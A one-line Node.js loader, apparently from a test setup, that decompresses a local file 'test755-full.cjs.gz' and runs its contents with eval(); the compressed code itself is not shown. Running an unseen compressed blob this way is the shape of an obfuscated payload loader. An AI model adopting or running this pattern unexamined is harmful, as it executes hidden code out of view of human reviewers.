const fs=require('fs'),zlib=require('zlib');const b=zlib.gunzipSync(fs.readFileSync('test755-full.cjs.gz')).toString();eval(b);
